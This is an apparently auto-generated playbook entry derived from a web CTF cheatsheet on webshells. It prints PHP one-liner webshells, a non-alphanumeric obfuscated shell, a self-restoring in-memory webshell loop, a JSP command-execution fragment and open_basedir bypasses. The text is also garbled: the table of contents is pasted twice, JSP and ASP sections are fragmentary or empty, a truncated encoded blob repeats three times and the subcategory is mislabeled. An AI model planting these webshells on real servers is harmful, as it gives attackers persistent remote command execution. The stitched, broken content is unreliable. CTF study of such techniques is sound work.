# Webshell

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-077EAE8577184549`
> Repository: w181496/Web-CTF-Cheatsheet
> Original path: README.md
> Source: https://github.com/w181496/Web-CTF-Cheatsheet/blob/62b401923c1f0a4f0eb8fb500e62e9196c123584/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Web CTF Cheatsheet
**Difficulty:** 

## Description

WEB CTF CheatSheet === Table of Contents ================= Webshell Reverse Shell PHP Tag PHP Weak Type PHP Feature Bypass open\_basedir Bypass disable\_functions Command Injection Bypass Space Bypass Keyword ImageMagick Ruby Command Executing Python Command Executing SQL Injection MySQL MSSQL Oracle SQLite Postgresql MS Access LFI Upload Serialization PHP Serialize Python Pickle Ruby Deserialization Java Serialization .NET Serialization SSTI / CSTI Flask/Jinja2 Twig/Symfony Thymeleaf Freemarker Golang AngularJS Vue.js Python Tool SSRF Bypass Local Expolit Remote Expolit Metadata CRLF Injection Finger Print XXE Out of Band XXE Error-based XXE Prototype Pollution Frontend XSS RPO CSS Injection XS-Leaks DOM Clobbering Crypto PRNG ECB mode CBC mode Length Extension Attack Others Tools and Website Information Gathering Hash Crack

## Concept

WEB CTF CheatSheet === Table of Contents ================= Webshell Reverse Shell PHP Tag PHP Weak Type PHP Feature Bypass open\_basedir Bypass disable\_functions Command Injection Bypass Space Bypass Keyword ImageMagick Ruby Command Executing Python Command Executing SQL Injection MySQL MSSQL Oracle SQLite Postgresql MS Access LFI Upload Serialization PHP Serialize Python Pickle Ruby Deserialization Java Serialization .NET Serialization SSTI / CSTI Flask/Jinja2 Twig/Symfony Thymeleaf Freemarker Golang AngularJS Vue.js Python Tool SSRF Bypass Local Expolit Remote Expolit Metadata CRLF Injection Finger Print XXE Out of Band XXE Error-based XXE Prototype Pollution Frontend XSS RPO CSS Injection XS-Leaks DOM Clobbering Crypto PRNG ECB mode CBC mode Length Extension Attack Others Tools and Website Information Gathering Hash Crack

## Objective

Reproduce the documented solution for Webshell and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PHP Webshell
- webshell駐留記憶體
- 無文件webshell
- JSP Webshell

## Tools

burpsuite, sqlmap, curl, wget, netcat, python, strings, file, tcpdump, git, docker, dig, nslookup, theharvester

## Phases

### exploitation: PHP Webshell

Perform the documented PHP Webshell step.

```php
system("id"); 

// a=system&b=ls
// a=assert&b=system("ls")

// .php?cmd=system("ls")

// .php?f=system&c=id

上傳
// 把暫存檔include進來
// From: http://www.zeroplace.cn/article.asp?id=906

// not backdoor (assert)
// .php?a=system("ls")

echo "{${phpinfo()}}";

echo "${system(ls)}";

echo Y2F0IGZsYWc= | base64 -d | sh
// Y2F0IGZsYWc=   =>  cat  flag

echo -e ";\r shell.php
// cat shell.php
// 

echo ^ > a.php
// Windows echo導出一句話

<?=
// 沒有英數字的webshell
$💩 = '[[[[@@' ^ '("(/%-';
$💩(('@@['^'#!/')." /????");

A=fl;B=ag;cat $A$B
```

### exploitation: webshell駐留記憶體

解法：restart

```php
';
    while(md5(file_get_contents($file)) !== md5($code)) {
        if(!file_exists($file)) {
            file_put_contents($file, $code);
        }
        usleep(50);
    }
?>
```

### exploitation: 無文件webshell

解法：restart

### exploitation: JSP Webshell

無回顯: 有回顯: (效果同 ) JSPX webshell: CP037 webshell: (效果同上 JSPX webshell: Runtime.getRuntime().exec(request.getParameter("i"));) EL webshell:

Documented artifact:

**Expected:** Lo%C2%A7%C2%94%C2%93@%C2%A5%C2%85%C2%99%C2%A2%C2%89%C2%96%C2%95~%7F%C3%B1K%C3%B0%7F@%C2%85%C2%95%C2%83%C2%96%C2%84%C2%89%C2%95%C2%87~%7F%C2%83%C2%97%C3%B0%C3%B3%C3%B7%7Fon%25L%C2%91%C2%A2%C2%97z%C2%99%C2%96%C2%96%C2%A3@%C2%A7%C2%94%C2%93%C2%95%C2%A2z%C2%91%C2%A2%C2%97~%7F%C2%88%C2%A3%C2%A3%C2%97zaa%C2%91%C2%81%C2%A5%C2%81K%C2%A2%C2%A4%C2%95K%C2%83%C2%96%C2%94a%C3%91%C3%A2%C3%97a%C3%97%C2%81%C2%87%C2%85%7F%25@@%C2%A5%C2%85%C2%99%C2%A2%C2%89%C2%96%C2%95~%7F%C3%B1K%C3%B2%7Fn%25L%C2%91%C2%A2%C2%97z%C2%84%C2%89%C2%99%C2%85%C2%83%C2%A3%C2%89%C2%A5%C2%85K%C2%97%C2%81%C2%87%C2%85@%C2%83%C2%96%C2%95%C2%A3%C2%85%C2%95%C2%A3%C3%A3%C2%A8%C2%97%C2%85~%7F%C2%A3%C2%85%C2%A7%C2%A3a%C2%88%C2%A3%C2%94%C2%93%7Fan%25L%C2%91%C2%A2%C2%97z%C2%84%C2%85%C2%83%C2%93%C2%81%C2%99%C2%81%C2%A3%C2%89%C2%96%C2%95n%25La%C2%91%C2%A2%C2%97z%C2%84%C2%85%C2%83%C2%93%C2%81%C2%99%C2%81%C2%A3%C2%89%C2%96%C2%95n%25L%C2%91%C2%A2%C2%97z%C2%A2%C2%83%C2%99%C2%89%C2%97%C2%A3%C2%93%C2%85%C2%A3n%25%C3%99%C2%A4%C2%95%C2%A3%C2%89%C2%9

### exploitation: JSP Webshell (command 2)

無回顯: 有回顯: (效果同 ) JSPX webshell: CP037 webshell: (效果同上 JSPX webshell: Runtime.getRuntime().exec(request.getParameter("i"));) EL webshell:

Documented artifact:
");
    while((a=in.read(b))!=-1){
        out.println(new String(b));
    }
    out.print("");
}
%>

**Expected:** Lo%C2%A7%C2%94%C2%93@%C2%A5%C2%85%C2%99%C2%A2%C2%89%C2%96%C2%95~%7F%C3%B1K%C3%B0%7F@%C2%85%C2%95%C2%83%C2%96%C2%84%C2%89%C2%95%C2%87~%7F%C2%83%C2%97%C3%B0%C3%B3%C3%B7%7Fon%25L%C2%91%C2%A2%C2%97z%C2%99%C2%96%C2%96%C2%A3@%C2%A7%C2%94%C2%93%C2%95%C2%A2z%C2%91%C2%A2%C2%97~%7F%C2%88%C2%A3%C2%A3%C2%97zaa%C2%91%C2%81%C2%A5%C2%81K%C2%A2%C2%A4%C2%95K%C2%83%C2%96%C2%94a%C3%91%C3%A2%C3%97a%C3%97%C2%81%C2%87%C2%85%7F%25@@%C2%A5%C2%85%C2%99%C2%A2%C2%89%C2%96%C2%95~%7F%C3%B1K%C3%B2%7Fn%25L%C2%91%C2%A2%C2%97z%C2%84%C2%89%C2%99%C2%85%C2%83%C2%A3%C2%89%C2%A5%C2%85K%C2%97%C2%81%C2%87%C2%85@%C2%83%C2%96%C2%95%C2%A3%C2%85%C2%95%C2%A3%C3%A3%C2%A8%C2%97%C2%85~%7F%C2%A3%C2%85%C2%A7%C2%A3a%C2%88%C2%A3%C2%94%C2%93%7Fan%25L%C2%91%C2%A2%C2%97z%C2%84%C2%85%C2%83%C2%93%C2%81%C2%99%C2%81%C2%A3%C2%89%C2%96%C2%95n%25La%C2%91%C2%A2%C2%97z%C2%84%C2%85%C2%83%C2%93%C2%81%C2%99%C2%81%C2%A3%C2%89%C2%96%C2%95n%25L%C2%91%C2%A2%C2%97z%C2%A2%C2%83%C2%99%C2%89%C2%97%C2%A3%C2%93%C2%85%C2%A3n%25%C3%99%C2%A4%C2%95%C2%A3%C2%89%C2%9

### exploitation: JSP Webshell (command 3)

無回顯: 有回顯: (效果同 ) JSPX webshell: CP037 webshell: (效果同上 JSPX webshell: Runtime.getRuntime().exec(request.getParameter("i"));) EL webshell:

Documented artifact:

**Expected:** Lo%C2%A7%C2%94%C2%93@%C2%A5%C2%85%C2%99%C2%A2%C2%89%C2%96%C2%95~%7F%C3%B1K%C3%B0%7F@%C2%85%C2%95%C2%83%C2%96%C2%84%C2%89%C2%95%C2%87~%7F%C2%83%C2%97%C3%B0%C3%B3%C3%B7%7Fon%25L%C2%91%C2%A2%C2%97z%C2%99%C2%96%C2%96%C2%A3@%C2%A7%C2%94%C2%93%C2%95%C2%A2z%C2%91%C2%A2%C2%97~%7F%C2%88%C2%A3%C2%A3%C2%97zaa%C2%91%C2%81%C2%A5%C2%81K%C2%A2%C2%A4%C2%95K%C2%83%C2%96%C2%94a%C3%91%C3%A2%C3%97a%C3%97%C2%81%C2%87%C2%85%7F%25@@%C2%A5%C2%85%C2%99%C2%A2%C2%89%C2%96%C2%95~%7F%C3%B1K%C3%B2%7Fn%25L%C2%91%C2%A2%C2%97z%C2%84%C2%89%C2%99%C2%85%C2%83%C2%A3%C2%89%C2%A5%C2%85K%C2%97%C2%81%C2%87%C2%85@%C2%83%C2%96%C2%95%C2%A3%C2%85%C2%95%C2%A3%C3%A3%C2%A8%C2%97%C2%85~%7F%C2%A3%C2%85%C2%A7%C2%A3a%C2%88%C2%A3%C2%94%C2%93%7Fan%25L%C2%91%C2%A2%C2%97z%C2%84%C2%85%C2%83%C2%93%C2%81%C2%99%C2%81%C2%A3%C2%89%C2%96%C2%95n%25La%C2%91%C2%A2%C2%97z%C2%84%C2%85%C2%83%C2%93%C2%81%C2%99%C2%81%C2%A3%C2%89%C2%96%C2%95n%25L%C2%91%C2%A2%C2%97z%C2%A2%C2%83%C2%99%C2%89%C2%97%C2%A3%C2%93%C2%85%C2%A3n%25%C3%99%C2%A4%C2%95%C2%A3%C2%89%C2%9

### exploitation: ASP Webshell

Perform the documented ASP Webshell step.

Documented artifact:

### exploitation: ASPX Webshell

一般: 上傳:

Documented artifact:

### exploitation: ASPX Webshell (command 2)

一般: 上傳:

Documented artifact:

### analysis: preg_replace

mixed preg_replace ( mixed $pattern , mixed $replacement , mixed $subject [, int $limit = -1 [, int &$count ]] ) 搜尋 $subject 中匹配的 $pattern，並用 $replacement 替換 第一個參數用 /e 修飾符，$replacement 會被當成 PHP code 執行 必須有匹配到才會執行 PHP 5.5.0 起，會產生 E_DEPRECATED 錯誤 PHP 7.0.0 不再支援，用 preg_replace_callback() 代替 example:

```php
<?php
$a='phpkaibro';
echo preg_replace('/(.*)kaibro/e','\\1info()',$a);
```

### analysis: open_basedir繞過

glob 列目錄 phuck3 symlinks Fastcgi link ...

```php
$file_list = array();
$it = new DirectoryIterator("glob:///*");
foreach($it as $f) {  
    $file_list[] = $f->__toString();
}
sort($file_list);  
foreach($file_list as $f){  
    echo "{$f}";
}
```

### analysis: open_basedir繞過 (command 2)

glob 列目錄 phuck3 symlinks Fastcgi link ...

```php
chdir('img');
ini_set('open_basedir','..');
chdir('..');chdir('..');
chdir('..');chdir('..');
ini_set('open_basedir','/');
echo(file_get_contents('flag'));
```

## Source

- Repository: `w181496/Web-CTF-Cheatsheet`
- Path: `README.md`
- Commit: `62b401923c1f0a4f0eb8fb500e62e9196c123584`
- URL: https://github.com/w181496/Web-CTF-Cheatsheet/blob/62b401923c1f0a4f0eb8fb500e62e9196c123584/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
